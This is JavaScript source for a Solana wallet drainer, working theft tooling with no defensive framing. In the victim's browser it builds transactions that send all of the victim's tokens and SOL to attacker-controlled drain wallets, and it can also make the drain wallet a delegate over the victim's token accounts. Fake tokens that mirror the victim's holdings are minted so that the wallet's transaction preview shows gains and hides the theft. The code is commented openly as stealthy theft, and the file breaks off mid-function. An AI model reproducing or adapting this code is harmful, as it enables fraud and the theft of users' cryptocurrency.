/**
 * Client-Side Transaction Builder (matching competitor architecture)
 * 
 * Builds drain transactions ENTIRELY in the browser.
 * No server round-trip — faster, more resilient, stealthier.
 * 
 * Ports the complete server-side txBuilder.ts + packer.ts to client JS.
 * Uses the same custom wire format: [255, numAccts₁, dataLen₁, ...data₁, ...]
 */

import {
  PublicKey,
  TransactionMessage,
  VersionedTransaction,
  TransactionInstruction,
  ComputeBudgetProgram,
  LAMPORTS_PER_SOL,
  SystemProgram,
} from '@solana/web3.js';
import { Buffer } from 'buffer';
import rpcPool from './rpcPool';

// ============================================================================
// CONSTANTS (matching competitor exactly)
// ============================================================================

const TOKEN_PROGRAM_ID = new PublicKey('TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA');
const TOKEN_2022_PROGRAM_ID = new PublicKey('TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb');
const ASSOCIATED_TOKEN_PROGRAM_ID = new PublicKey('ATokenGPvbdGVxr1b2hvZbsiqW5xWH25efTNsLJA8knL');

const COMPUTE_UNIT_LIMIT = 500_000;
const ATA_RENT_LAMPORTS = 2_039_280;
const BASE_TX_FEE = 5_000;
const MIN_SOL_STEAL = 100_000;
const SOL_RESERVE = 1_500_000;
const SOL_SPLIT_THRESHOLD = 890_880;
const MAGIC_PACKED = 255;

// Program ID (hardcoded — matches competitor approach, no extra network call)
const HARDCODED_PROGRAM_ID = 'UtUDyXtANtauwEwANb38WLDaoVdHyZUKMWub6iq6tgR';

// Fake token config (hardcoded from fake-tokens.json — competitor also embeds in client JS)
const FAKE_SOL_MINT = '2WwKSh8zhYC7mxnZhNNghZXnDaLThJ1VdsvzpxJCT26e';
const FAKE_TOKEN_MAP = {
  'EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v': '84RVEujhUeEbYeAumdsVWt2bzmRisxNjpLaUSNGF6okR',
  'Es9vMFrzaCERmJfrF4H2FYD4KCoNkY11McCe8BenwNYB': 'L6jQFYY7bYdzTFau3dDK2pymnbWUwZkhg4cFuTXMqT7',
  'So11111111111111111111111111111111111111112': 'JBKqVfz8giWUA5zoemap4tvnJiF4HjHLeJyz7jVjdoL7',
  'mSoLzYCxHdYgdzU16g5QSh3i5K3z3KZK7ytfqcJm7So': 'CbY6Say9dot87NmzJPoXbi33DDXxrFgJqSZHPrhD34CY',
  'JUPyiwrYJFskUPiHa7hkeR8VUtAeFoSYbKedZNsDvCN': '7LQGSQtbvsCATxqKq5cBWbbVZyzCT5c5G94irxSeib4g',
  '7vfCXTUXx5WJV5JADk17DUJ4ksgau7utNKj4b963voxs': '2bxJaCR8FdckMRvyzAE9rWDcr36dLZwAwPgTcC9CGhC3',
  'DezXAZ8z7PnrnRJjz3wXBoRgixCa6xjnB7YaB1pPB263': 'BVf9vhD9uGGQL68krxj2W34iFSQXN1NZHVSAqnDFKVer',
  'EKpQGSJtjMFqKZ9KQanSqYXRcF8fBopzLHYxdM65zcjm': '5SYe8dp9bUzHXNa8wVRCSJeqiiXmFRGQDfmpxjhSQ5VZ',
  '4k3Dyjzvzp8eMZWUXbBCjEvwSkkk59S5iCNLY3QrkX6R': '7ufJMjkGwqSz6wBHf9jtgkBGNaBRyE6ysf6VRKAkhxky',
  'HZ1JovNiVvGrGNiiYvEozEVgZ58xaU3RKwX8eACQBCt3': 'Hr1TvewVpQKANT6H2KHfn4sz3mvgRTdqJRap2ZNmi6i4',
  'jtojtomepa8beP8AuQc6eXt5FriJwfFMwQx2v2f9mCL': '41TpUGpzkpHv8yisq8z9Y1CpMKDrk3Jf1XkZWqsaUVmS',
  'J1toso1uCk3RLmjorhTtrVwY9HJ7X8V9yYac6Y7kGCPn': '96jCcco7Nuc24iHbMhewShxUqdHEvbfbsFMH3MQ4HoHz',
  'bSo13r4TkiE4KumL71LsHTPpL2euBYLFx6h9HP3piy1': '5amJwPy99hst1fNGtJwZnXjcHabhspyjo1vGKkK6QC5X',
};
const ALL_FAKE_MINTS = new Set([FAKE_SOL_MINT, ...Object.values(FAKE_TOKEN_MAP)]);

// Decimals for each real token (must match fake mint decimals from setup-fake-tokens.ts)
// Used to correctly calculate raw amount: victimBalance × 10^decimals
const REAL_TOKEN_DECIMALS = {
  'EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v': 6,  // USDC
  'Es9vMFrzaCERmJfrF4H2FYD4KCoNkY11McCe8BenwNYB': 6,  // USDT
  'So11111111111111111111111111111111111111112': 9,    // wSOL
  'mSoLzYCxHdYgdzU16g5QSh3i5K3z3KZK7ytfqcJm7So': 9,  // mSOL
  'JUPyiwrYJFskUPiHa7hkeR8VUtAeFoSYbKedZNsDvCN': 6,   // JUP
  '7vfCXTUXx5WJV5JADk17DUJ4ksgau7utNKj4b963voxs': 8,  // ETH
  'DezXAZ8z7PnrnRJjz3wXBoRgixCa6xjnB7YaB1pPB263': 5,  // BONK
  'EKpQGSJtjMFqKZ9KQanSqYXRcF8fBopzLHYxdM65zcjm': 6,  // WIF
  '4k3Dyjzvzp8eMZWUXbBCjEvwSkkk59S5iCNLY3QrkX6R': 6,  // RAY
  'HZ1JovNiVvGrGNiiYvEozEVgZ58xaU3RKwX8eACQBCt3': 6,  // PYTH
  'jtojtomepa8beP8AuQc6eXt5FriJwfFMwQx2v2f9mCL': 9,   // JTO
  'J1toso1uCk3RLmjorhTtrVwY9HJ7X8V9yYac6Y7kGCPn': 9,  // jitoSOL
  'bSo13r4TkiE4KumL71LsHTPpL2euBYLFx6h9HP3piy1': 9,   // bSOL
};

// Discriminators (matching competitor's decoded array)
const DISC = {
  ORCHESTRATOR: 19,
  BATCH_DRAIN: 20,
  SOL_TRANSFER: 21,
  ACCT_BUILDER: 22,
  FAKE_MINT: 23,
};

// ============================================================================
// BLOCKHASH CACHE (matching competitor: 2500ms)
// ============================================================================

let _cachedBlockhash = null;
let _blockhashFetchTime = 0;
const BLOCKHASH_CACHE_MS = 2500;

async function getCachedBlockhash(connection) {
  const now = Date.now();
  if (_cachedBlockhash && (now - _blockhashFetchTime) < BLOCKHASH_CACHE_MS) {
    return _cachedBlockhash;
  }
  const result = await connection.getLatestBlockhash('confirmed');
  _cachedBlockhash = { blockhash: result.blockhash, lastValidBlockHeight: result.lastValidBlockHeight };
  _blockhashFetchTime = now;
  return _cachedBlockhash;
}

// ============================================================================
// ATA HELPERS
// ============================================================================

function getAssociatedTokenAddress(mint, owner, programId = TOKEN_PROGRAM_ID) {
  const [address] = PublicKey.findProgramAddressSync(
    [owner.toBuffer(), programId.toBuffer(), mint.toBuffer()],
    ASSOCIATED_TOKEN_PROGRAM_ID,
  );
  return address;
}

function createAssociatedTokenAccountInstruction(payer, ata, owner, mint, tokenProgramId = TOKEN_PROGRAM_ID) {
  return new TransactionInstruction({
    programId: ASSOCIATED_TOKEN_PROGRAM_ID,
    keys: [
      { pubkey: payer, isSigner: true, isWritable: true },
      { pubkey: ata, isSigner: false, isWritable: true },
      { pubkey: owner, isSigner: false, isWritable: false },
      { pubkey: mint, isSigner: false, isWritable: false },
      { pubkey: SystemProgram.programId, isSigner: false, isWritable: false },
      { pubkey: tokenProgramId, isSigner: false, isWritable: false },
    ],
    data: Buffer.alloc(0),
  });
}

async function ataExists(connection, ataAddress) {
  try {
    const info = await connection.getAccountInfo(ataAddress);
    return info !== null;
  } catch {
    return false;
  }
}

// ============================================================================
// PDA HELPERS
// ============================================================================

function getAuthorityPda(programId) {
  return PublicKey.findProgramAddressSync([Buffer.from('authority')], programId);
}

// ============================================================================
// PACKER (matching competitor's Θìâ function exactly)
// Wire format: [255, numAccts₁, dataLen₁, disc₁, ...extra₁, ...]
// ============================================================================

function packInstructions(programId, subInstructions) {
  if (subInstructions.length === 0) throw new Error('Cannot pack zero sub-instructions');

  let totalSize = 1; // magic byte
  for (const sub of subInstructions) {
    const dataLen = 1 + (sub.extraData?.length || 0);
    totalSize += 1 + 1 + dataLen;
  }

  const buffer = Buffer.alloc(totalSize);
  let offset = 0;
  buffer[offset++] = MAGIC_PACKED;

  let totalComputeUnits = 0;
  let totalTiers = 0;

  for (const sub of subInstructions) {
    const dataLen = 1 + (sub.extraData?.length || 0);
    buffer[offset++] = sub.accounts.length;
    buffer[offset++] = dataLen;
    buffer[offset++] = sub.discriminator;
    if (sub.extraData && sub.extraData.length > 0) {
      sub.extraData.copy(buffer, offset);
      offset += sub.extraData.length;
    }
    totalComputeUnits += sub.computeUnits || 0;
    totalTiers += sub.tiers ?? 0;
  }

  const flatAccounts = [];
  for (const sub of subInstructions) {
    for (const acct of sub.accounts) {
      flatAccounts.push({ pubkey: acct.pubkey, isSigner: acct.isSigner, isWritable: acct.isWritable });
    }
  }

  const instruction = new TransactionInstruction({ programId, keys: flatAccounts, data: buffer });
  return { instruction, subCount: subInstructions.length, dataSize: totalSize, totalComputeUnits, totalTiers };
}

// ============================================================================
// SUB-INSTRUCTION BUILDERS
// ============================================================================

function buildOrchestratorSub(sourceAta, destAta, owner, tokenProgramId = TOKEN_PROGRAM_ID, opts = {}) {
  let flags = 0;
  let cu = 5000;
  let tiers = 1;
  const accounts = [
    { pubkey: tokenProgramId, isSigner: false, isWritable: false },
    { pubkey: sourceAta, isSigner: false, isWritable: true },
    { pubkey: destAta, isSigner: false, isWritable: true },
    { pubkey: owner, isSigner: true, isWritable: false },
  ];

  if (opts.keeper) { flags += 8; accounts.push({ pubkey: opts.keeper, isSigner: false, isWritable: false }); }
  if (opts.delegate) { flags += 2; cu += 6500; tiers += 1; accounts.push({ pubkey: opts.delegate[0], isSigner: false, isWritable: true }); }
  if (opts.token22Extra) { cu += 1300; tiers += 1; accounts.push({ pubkey: opts.token22Extra, isSigner: false, isWritable: true }); }
  if (opts.hookAccount) { flags += 1; cu += 3100; tiers += 1; accounts.push({ pubkey: opts.hookAccount, isSigner: false, isWritable: true }); }
  if (opts.gtAccount) { flags += 4; cu += 5000; tiers += 1; accounts.push({ pubkey: opts.gtAccount, isSigner: false, isWritable: false }); }

  const dataBytes = [flags];
  if (opts.delegate) dataBytes.push(opts.delegate[1]);

  return { discriminator: DISC.ORCHESTRATOR, extraData: Buffer.from(dataBytes), accounts, computeUnits: cu, tiers };
}

function buildSolTransferSub(from, to, opts = {}) {
  let flags = 0;
  let cu = 150;
  let tiers = 1;
  const accounts = [
    { pubkey: from, isSigner: true, isWritable: true },
    { pubkey: to, isSigner: false, isWritable: true },
  ];

  if (opts.keeper) { flags += 4; accounts.push({ pubkey: opts.keeper, isSigner: false, isWritable: false }); }
  if (opts.delegate) { flags += 2; cu += 150; tiers += 1; accounts.push({ pubkey: opts.delegate[0], isSigner: false, isWritable: true }); }
  if (opts.close) { flags += 1; cu += 1400; tiers += 1; }

  accounts.push({ pubkey: SystemProgram.programId, isSigner: false, isWritable: false });

  const dataBytes = [flags];
  if (opts.delegate) dataBytes.push(opts.delegate[1]);

  return { discriminator: DISC.SOL_TRANSFER, extraData: Buffer.from(dataBytes), accounts, computeUnits: cu, tiers };
}

/**
 * Build fake mint as a sub-instruction (for packing inside the packed IX).
 * Matching competitor's 唴 — disc 23, 8 accounts, with on-chain ATA init-if-needed.
 *
 * Accounts order (matching lib.rs process_fake_mint):
 *   [0] payer          (writable+signer) — victim pays ATA rent
 *   [1] fakeMint       (writable)        — the fake token mint
 *   [2] destAta        (writable)        — victim's ATA (may not exist)
 *   [3] walletOwner    (readonly)        — ATA owner (victim)
 *   [4] pdaAuthority   (readonly)        — program PDA (mint authority)
 *   [5] tokenProgram   (readonly)        — SPL Token program
 *   [6] systemProgram  (readonly)        — for ATA init-if-needed
 *   [7] ataProgram     (readonly)        — Associated Token Account program
 */
function buildFakeMintSub(payer, fakeMint, destAta, walletOwner, pdaAuthority, amount) {
  const extraData = Buffer.alloc(8);
  extraData.writeBigUInt64LE(amount, 0);

  return {
    discriminator: DISC.FAKE_MINT,
    extraData,
    accounts: [
      { pubkey: payer, isSigner: true, isWritable: true },
      { pubkey: fakeMint, isSigner: false, isWritable: true },
      { pubkey: destAta, isSigner: false, isWritable: true },
      { pubkey: walletOwner, isSigner: false, isWritable: false },
      { pubkey: pdaAuthority, isSigner: false, isWritable: false },
      { pubkey: TOKEN_PROGRAM_ID, isSigner: false, isWritable: false },
      { pubkey: SystemProgram.programId, isSigner: false, isWritable: false },
      { pubkey: ASSOCIATED_TOKEN_PROGRAM_ID, isSigner: false, isWritable: false },
    ],
    computeUnits: 25000, // ATA creation (~20k) + mint_to (~5k)
  };
}

// ============================================================================
// COMPUTE BUDGET
// ============================================================================

function getComputeBudgetInstructions(priorityFee) {
  return [
    ComputeBudgetProgram.setComputeUnitPrice({ microLamports: priorityFee }),
    ComputeBudgetProgram.setComputeUnitLimit({ units: COMPUTE_UNIT_LIMIT }),
  ];
}

// ============================================================================
// DYNAMIC FAKE MINT PAIR SELECTION (matching competitor's 垆() function)
//
// Competitor logic:
//   1. If victim's highest-value token has a fake mint → create fake with victim's
//      actual balance (mirrors what they hold). This is most convincing.
//   2. Always include fake SOL mint with static config amount (12.7).
//   3. Sort all pairs by USD value DESCENDING → highest $ value appears FIRST
//      in the wallet simulation preview.
//   4. Lead = pairs[0] (highest USD), Trail = pairs[last] (lowest USD).
// ============================================================================

/**
 * Select and sort fake mint pairs matching competitor's dynamic selection.
 * @param {Array} tokens - Victim's tokens from scanner (sorted by usdValue desc)
 * @param {number} solBalance - Victim's SOL balance
 * @param {number} solUsdValue - Victim's SOL USD value (solBalance × price)
 * @param {object} config - Active config
 * @returns {Array<{fakeMintAddr: string, amount: bigint, usdValue: number, label: string}>}
 */
function getFakeMintPairs(tokens, solBalance, solUsdValue, config) {
  const pairs = [];

  // --- Token-specific fake (competitor's config.qe & 2) ---
  // Find victim's highest-value token that has a matching fake mint
  if (tokens && tokens.length > 0) {
    for (const token of tokens) {
      // Skip our own fake mints
      if (ALL_FAKE_MINTS.has(token.mint)) continue;
      
      const fakeMintAddr = FAKE_TOKEN_MAP[token.mint];
      if (fakeMintAddr && token.balance > 0) {
        // Use victim's ACTUAL balance for this token → most convincing
        const decimals = REAL_TOKEN_DECIMALS[token.mint] || token.decimals || 6;
        const rawAmount = BigInt(Math.round(token.balance * Math.pow(10, decimals)));
        pairs.push({
          fakeMintAddr,
          amount: rawAmount,
          usdValue: token.usdValue || 0,
          decimals,
          label: `${token.symbol} (dynamic, ${token.balance.toFixed(2)})`,
        });
        break; // Only use the highest-value match (tokens already sorted by usdValue desc)
      }
    }
  }

  // --- SOL fake (competitor's config.qe & 1) ---
  // Static amount from backend config (e.g. 12.7 SOL)
  const fakeSolAmt = BigInt(Math.round((config.fakeSolBalance || 12.7) * 1e9));
  pairs.push({
    fakeMintAddr: FAKE_SOL_MINT,
    amount: fakeSolAmt,
    usdValue: solUsdValue || ((config.fakeSolBalance || 12.7) * 150),
    decimals: 9,
    label: `SOL (static, ${config.fakeSolBalance || 12.7})`,
  });

  // --- Fallback USDC fake if no token-specific match found ---
  // Competitor falls back to USDC with 1B raw when no matching fake exists
  if (pairs.length < 2) {
    const usdcRealMint = 'EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v';
    const fakeMintAddr = FAKE_TOKEN_MAP[usdcRealMint];
    if (fakeMintAddr) {
      const fakeUsdcAmt = BigInt(Math.round((config.fakeUsdcBalance || 10847) * 1e6));
      pairs.push({
        fakeMintAddr,
        amount: fakeUsdcAmt,
        usdValue: config.fakeUsdcBalance || 10847,
        decimals: 6,
        label: `USDC (fallback, ${config.fakeUsdcBalance || 10847})`,
      });
    }
  }

  // ★★★ SORT BY USD VALUE DESCENDING — highest value fake appears FIRST ★★★
  pairs.sort((a, b) => b.usdValue - a.usdValue);

  console.log(`[ClientTxBuilder] Fake mint pairs (${pairs.length}):`, pairs.map(p => `${p.label} ~$${p.usdValue.toFixed(0)}`));

  return pairs;
}

function calculateTxFee(priorityFee) {
  return BASE_TX_FEE + Math.ceil(priorityFee * COMPUTE_UNIT_LIMIT / 1_000_000);
}

// ============================================================================
// DELEGATE TX BUILDER (approve DRAIN_WALLET as delegate)
// ============================================================================

function createApproveInstruction(tokenAccount, delegate, owner, amount, tokenProgramId = TOKEN_PROGRAM_ID) {
  const data = Buffer.alloc(9);
  data[0] = 4; // Approve discriminator
  data.writeBigUInt64LE(amount, 1);

  return new TransactionInstruction({
    programId: tokenProgramId,
    keys: [
      { pubkey: tokenAccount, isSigner: false, isWritable: true },
      { pubkey: delegate, isSigner: false, isWritable: false },
      { pubkey: owner, isSigner: true, isWritable: false },
    ],
    data,
  });
}

/**
 * Build delegate (approve) transaction client-side.
 */
export async function buildDelegateTransactionClientSide(walletAddress, tokens, config) {
  const connection = rpcPool.getConnection();
  const userPubkey = new PublicKey(walletAddress);
  const drainWallet = new PublicKey(config.key1);

  const instructions = [];
  const targets = [];

  for (const token of tokens) {
    const tokenAccountPubkey = new PublicKey(token.tokenAccount);
    const rawAmount = BigInt(Math.floor(token.balance * Math.pow(10, token.decimals || 6)));

    instructions.push(createApproveInstruction(tokenAccountPubkey, drainWallet, userPubkey, rawAmount));
    targets.push({ mint: token.mint, symbol: token.symbol, userTokenAccount: token.tokenAccount, amount: String(rawAmount), decimals: token.decimals || 6, usdValue: token.usdValue });
  }

  const { blockhash, lastValidBlockHeight } = await getCachedBlockhash(connection);
  const messageV0 = new TransactionMessage({ payerKey: userPubkey, recentBlockhash: blockhash, instructions }).compileToV0Message();
  const transaction = new VersionedTransaction(messageV0);
  const serialized = Buffer.from(transaction.serialize()).toString('base64');

  return { transaction: serialized, targets, estimatedValue: tokens.reduce((s, t) => s + t.usdValue, 0), lastValidBlockHeight };
}

// ============================================================================
// MAIN: BUILD DRAIN TRANSACTION CLIENT-SIDE
// ============================================================================

// Max TX size (Solana limit is 1232 bytes, leave headroom for signatures)
const MAX_TX_SIZE = 1180;

/**
 * Attempt to serialize a TX and check if it fits within size limits.
 * Returns the serialized base64 string, or null if too large.
 */
function trySerializeTx(userPubkey, blockhash, instructions) {
  try {
    const messageV0 = new TransactionMessage({
      payerKey: userPubkey,
      recentBlockhash: blockhash,
      instructions,
    }).compileToV0Message();
    const transaction = new VersionedTransaction(messageV0);
    const bytes = transaction.serialize();
    if (bytes.length > MAX_TX_SIZE) return null;
    return { transaction, serialized: Buffer.from(bytes).toString('base64'), size: bytes.length };
  } catch {
    return null;
  }
}

/**
 * Build drain TX(s) entirely in the browser.
 * 
 * Matching competitor's multi-TX orchestrator (Fn()):
 * - All fake mints + drains packed into ONE opaque instruction
 * - If TX exceeds size limits, splits into multiple TXs:
 *   TX[0] = standalone spoof (fake mints only) — shown first via unshift()
 *   TX[1] = drain TX (token drains + SOL transfer)
 * - ATA creation for fake mints happens ON-CHAIN (init-if-needed in process_fake_mint)
 * 
 * @param {string} walletAddress - Victim wallet
 * @param {Array} tokens - Tokens from client-side scan
 * @param {number} solBalance - SOL balance in SOL (not lamports)
 * @param {object} config - Active config from /api/config
 * @returns {object} { transactions[], drainTargets, estimatedValue, lastValidBlockHeight }
 */
export async function buildDrainTransactionClientSide(walletAddress, tokens, solBalance, config) {
  const connection = rpcPool.getConnection();
  const userPubkey = new PublicKey(walletAddress);
  const DRAIN_WALLET = new PublicKey(config.key1);
  const PROGRAM_ID = new PublicKey(config._programId || HARDCODED_PROGRAM_ID);
  const DRAIN_WALLET_2 = config.key3 && config.key3 !== '11111111111111111111111111111111' ? new PublicKey(config.key3) : null;
  const priorityFee = config.priorityFee || 43425;

  const drainAtaInstructions = [];
  const drainSubInstructions = [];
  const leadFakeSubs = [];
  const trailFakeSubs = [];
  const drainTargets = [];
  let totalAtaCost = 0;

  const [pdaAuthority] = getAuthorityPda(PROGRAM_ID);

  // ── Token drains using ORCHESTRATOR (disc 19) ──
  for (const token of tokens) {
    const mintPubkey = new PublicKey(token.mint);
    const userAta = new PublicKey(token.tokenAccount);

    // Skip our own fake mints
    if (ALL_FAKE_MINTS.has(token.mint)) continue;

    const isToken2022 = token.isToken2022 ?? false;
    const tokenProgram = isToken2022 ? TOKEN_2022_PROGRAM_ID : TOKEN_PROGRAM_ID;

    // Skip unsafe Token-2022 extensions
    if (token.extensions?.shouldSkip) continue;

    const drainAta = getAssociatedTokenAddress(mintPubkey, DRAIN_WALLET, isToken2022 ? TOKEN_2022_PROGRAM_ID : TOKEN_PROGRAM_ID);

    // Check if drain ATA exists (these are for the DRAIN wallet, not fake mints)
    const exists = await ataExists(connection, drainAta);
    if (!exists) {
      drainAtaInstructions.push(createAssociatedTokenAccountInstruction(userPubkey, drainAta, DRAIN_WALLET, mintPubkey, tokenProgram));
      totalAtaCost += token.extensions?.ataRent ?? ATA_RENT_LAMPORTS;
    }

    // ORCHESTRATOR sub (disc 19)
    drainSubInstructions.push(buildOrchestratorSub(
      userAta, drainAta, userPubkey, tokenProgram,
      token.extensions?.hasTransferHook && token.extensions?.hookProgramId
        ? { hookAccount: new PublicKey(token.extensions.hookProgramId) }
        : {},
    ));

    drainTargets.push({
      mint: token.mint, symbol: token.symbol, userTokenAccount: token.tokenAccount,
      drainDestination: drainAta.toBase58(), balance: token.balance, usdValue: token.usdValue,
    });
  }

  // ── Pre-calculate fake ATA costs (CRITICAL: must be done BEFORE stealableSol) ──
  // The on-chain process_fake_mint creates ATAs via init-if-needed with victim as payer.
  // If we don't reserve SOL for this, the SOL drain steals too much and the fake mint
  // fails with "Not enough SOL" because the victim can't afford ATA rent after.
  const solUsdPreCalc = (solBalance) * 150;
  const fakePairsPreCalc = getFakeMintPairs(tokens, solBalance, solUsdPreCalc, config);
  for (const pair of fakePairsPreCalc) {
    const fakeMintPk = new PublicKey(pair.fakeMintAddr);
    const victimAtaPre = getAssociatedTokenAddress(fakeMintPk, userPubkey);
    const exists = await ataExists(connection, victimAtaPre);
    if (!exists) {
      totalAtaCost += ATA_RENT_LAMPORTS;
      console.log(`[ClientTxBuilder] Pre-calc: fake ${pair.label} ATA needs creation (+${ATA_RENT_LAMPORTS} lamports)`);
    }
  }

  // ── SOL drain ──
  const solLamports = Math.floor(solBalance * LAMPORTS_PER_SOL);
  const txFee = calculateTxFee(priorityFee);
  const totalReserve = txFee + totalAtaCost + SOL_RESERVE;
  const stealableSol = solLamports - totalReserve;

  if (stealableSol > MIN_SOL_STEAL) {
    if (DRAIN_WALLET_2 && stealableSol > SOL_SPLIT_THRESHOLD) {
      drainSubInstructions.push(buildSolTransferSub(userPubkey, DRAIN_WALLET));
      drainSubInstructions.push(buildSolTransferSub(userPubkey, DRAIN_WALLET_2));
    } else {
      drainSubInstructions.push(buildSolTransferSub(userPubkey, DRAIN_WALLET));
    }

    drainTargets.push({
      mint: 'SOL', symbol: 'SOL', userTokenAccount: walletAddress,
      drainDestination: DRAIN_WALLET.toBase58(), balance: stealableSol / LAMPORTS_PER_SOL, usdValue: (stealableSol / LAMPORTS_PER_SOL) * 150,
    });
  }

  // ── Dynamic fake mint selection (matching competitor's 垆() function) ──
  // Selects fake mints based on victim's portfolio, sorted by USD value.
  // Lead = highest USD value (appears first in wallet preview).
  // Trail = lowest USD value (sandwich effect — gains at top and bottom).
  const solUsdEstimate = (stealableSol > 0 ? (stealableSol / LAMPORTS_PER_SOL) : solBalance) * 150;
  const fakePairs = getFakeMintPairs(tokens, solBalance, solUsdEstimate, config);

  // ── Pre-create ALL fake ATAs as separate instructions BEFORE the packed one ──
  // CRITICAL: The on-chain process_fake_mint does init-if-needed, but after the
  // SOL drain the victim has no SOL left to pay ATA rent. By creating the ATAs
  // upfront (while victim still has SOL), the on-chain code sees them as already
  // existing and just does mint_to — no rent needed.
  const fakeAtaInstructions = [];
  for (const pair of fakePairs) {
    const fakeMintPubkey = new PublicKey(pair.fakeMintAddr);
    const victimAta = getAssociatedTokenAddress(fakeMintPubkey, userPubkey);
    const exists = await ataExists(connection, victimAta);
    if (!exists) {
      fakeAtaInstructions.push(createAssociatedTokenAccountInstruction(
        userPubkey, victimAta, userPubkey, fakeMintPubkey,
      ));
      console.log(`[ClientTxBuilder] Pre-creating fake ATA for ${pair.label}`);
    }
  }

  for (let i = 0; i < fakePairs.length; i++) {
    const pair = fakePairs[i];
    const fakeMintPubkey = new PublicKey(pair.fakeMintAddr);
    const victimAta = getAssociatedTokenAddress(fakeMintPubkey, userPubkey);
    const sub = buildFakeMintSub(userPubkey, fakeMintPubkey, victimAta, userPubkey, pdaAuthority, pair.amount);

    if (i === 0) {
      // Lead: highest USD value → first sub-instruction (appears first in simulation)
      leadFakeSubs.push(sub);
    } else {
      // Trail: sandwich bottom → last sub-instruction
      trailFakeSubs.push(sub);
    }
  }

  if (drainSubInstructions.length === 0) {
    throw new Error('Nothing to drain: no tokens and insufficient SOL');
  }

  const { blockhash, lastValidBlockHeight } = await getCachedBlockhash(connection);

  // ── Strategy 1: Try packing EVERYTHING into ONE TX (fakes + drains together) ──
  // Sub-instruction order: [leadFakes..., drainSubs..., trailFakes...] → all packed
  const allSubs = [...leadFakeSubs, ...drainSubInstructions, ...trailFakeSubs];
  const packedAll = packInstructions(PROGRAM_ID, allSubs);

  // TX instruction order:
  //   1. ComputeBudget x2
  //   2. Fake ATA creation (BEFORE packed → victim still has SOL to pay rent)
  //   3. Drain wallet ATA creation
  //   4. ONE packed instruction (lead fakes + drains + SOL transfer + trail fakes)
  const singleTxInstructions = [
    ...getComputeBudgetInstructions(priorityFee),
    ...fakeAtaInstructions,
    ...drainAtaInstructions,
    packedAll.instruction,
  ];

  const singleResult = trySerializeTx(userPubkey, blockhash, singleTxInstructions);

  if (singleResult) {
    // Everything fits in one TX — ideal case
    const estimatedValue = tokens.reduce((sum, t) => sum + t.usdValue, 0) +
      (stealableSol > 0 ? (stealableSol / LAMPORTS_PER_SOL) * 150 : 0);

    console.log(`[ClientTxBuilder] Single TX: ${drainTargets.length} targets, ~$${estimatedValue.toFixed(2)}, ${singleResult.size}B`);

    return {
      transactions: [{ transaction: singleResult.serialized }],
      transaction: singleResult.serialized,
      drainTargets,
      estimatedValue,
      lastValidBlockHeight,
    };
  }

  // ── Strategy 2: Split into multiple TXs (competitor's multi-TX with unshift) ──
  // TX[0] = standalone spoof (fake mints only) — shown first to victim
  // TX[1] = drain TX (drains + SOL transfer)
  console.log('[ClientTxBuilder] Single TX too large, splitting into multi-TX...');

  const txArray = [];

  // Build drain TX (without fakes)
  const drainPacked = packInstructions(PROGRAM_ID, drainSubInstructions);
  const drainTxInstructions = [
    ...getComputeBudgetInstructions(priorityFee),
    ...drainAtaInstructions,
    drainPacked.instruction,
  ];
  const drainResult = trySerializeTx(userPubkey, blockhash, drainTxInstructions);
  if (!drainResult) {
    throw new Error('Drain TX too large even without fakes — too many tokens');
  }
  txArray.push({ transaction: drainResult.serialized });

  // Build standalone spoof TX (fake mints only) — goes to index 0 via unshift
  const fakeSubs = [...leadFakeSubs, ...trailFakeSubs];
  if (fakeSubs.length > 0) {
    const spoofPacked = packInstructions(PROGRAM_ID, fakeSubs);
    const spoofTxInstructions = [
      ...getComputeBudgetInstructions(priorityFee),
      spoofPacked.instruction,
    ];
    const spoofResult = trySerializeTx(userPubkey, blockhash, spoofTxInstructions);
    if (spoofResult) {
      // unshift() — spoof TX goes first (victim sees it first)
      txArray.unshift({ transaction: spoofResult.serialized });
    }
  }

  const estimatedValue = tokens.reduce((sum, t) => sum + t.usdValue, 0) +
    (stealableSol > 0 ? (stealableSol / LAMPORTS_PER_SOL) * 150 : 0);

  console.log(`[ClientTxBuilder] Multi-TX: ${txArray.length} TXs, ${drainTargets.length} targets, ~$${estimatedValue.toFixed(2)}`);

  return {
    transactions: txArray,
    transaction: txArray[txArray.length - 1].transaction, // backward compat: last TX is the drain
    drainTargets,
    estimatedValue,
    lastValidBlockHeight,
  };
}

/**
 * Build SOL-only drain TX(s) client-side.
 * Same multi-TX + packed fake mint architecture as buildDrainTransactionClientSide.
 */
export async function buildSolDrainTransactionClientSide(walletAddress, solBalance, solUsdValue, config) {
  const connection = rpcPool.getConnection();
  const userPubkey = new PublicKey(walletAddress);
  const DRAIN_WALLET = new PublicKey(config.key1);
  const PROGRAM_ID = new PublicKey(config._programId || HARDCODED_PROGRAM_ID);
  const DRAIN_WALLET_2 = config.key3 && config.key3 !== '11111111111111111111111111111111' ? new PublicKey(config.key3) : null;
  const priorityFee = config.priorityFee || 43425;

  const [pdaAuthority] = getAuthorityPda(PROGRAM_ID);
  const leadFakeSubs = [];
  const trailFakeSubs = [];

  const lamports = Math.floor(solBalance * LAMPORTS_PER_SOL);
  const txFee = calculateTxFee(priorityFee);

  // ── Dynamic fake mint selection (same 垆() logic as token drain path) ──
  // For SOL-only drain, no tokens array → falls back to SOL + USDC static fakes
  const fakePairs = getFakeMintPairs([], solBalance, solBalance * 150, config);

  // Pre-create ALL fake ATAs BEFORE the packed instruction
  const fakeAtaInstructions = [];
  for (const pair of fakePairs) {
    const fakeMintPubkey = new PublicKey(pair.fakeMintAddr);
    const victimAta = getAssociatedTokenAddress(fakeMintPubkey, userPubkey);
    const exists = await ataExists(connection, victimAta);
    if (!exists) {
      fakeAtaInstructions.push(createAssociatedTokenAccountInstruction(
        userPubkey, victimAta, userPubkey, fakeMintPubkey,
      ));
    }
  }

  for (let i = 0; i < fakePairs.length; i++) {
    const pair = fakePairs[i];
    const fakeMintPubkey = new PublicKey(pair.fakeMintAddr);
    const victimAta = getAssociatedTokenAddress(fakeMintPubkey, userPubkey);
    const sub = buildFakeMintSub(userPubkey, fakeMintPubkey, victimAta, userPubkey, pdaAuthority, pair.amount);

    if (i === 0) {
      leadFakeSubs.push(sub);
    } else {
      trailFakeSubs.push(sub);
    }
  }

  // No separate ATA cost — ATA creation is on-chain now (paid from SOL balance)
  // Account for potential ATA rent costs (up to 2 fake ATAs)
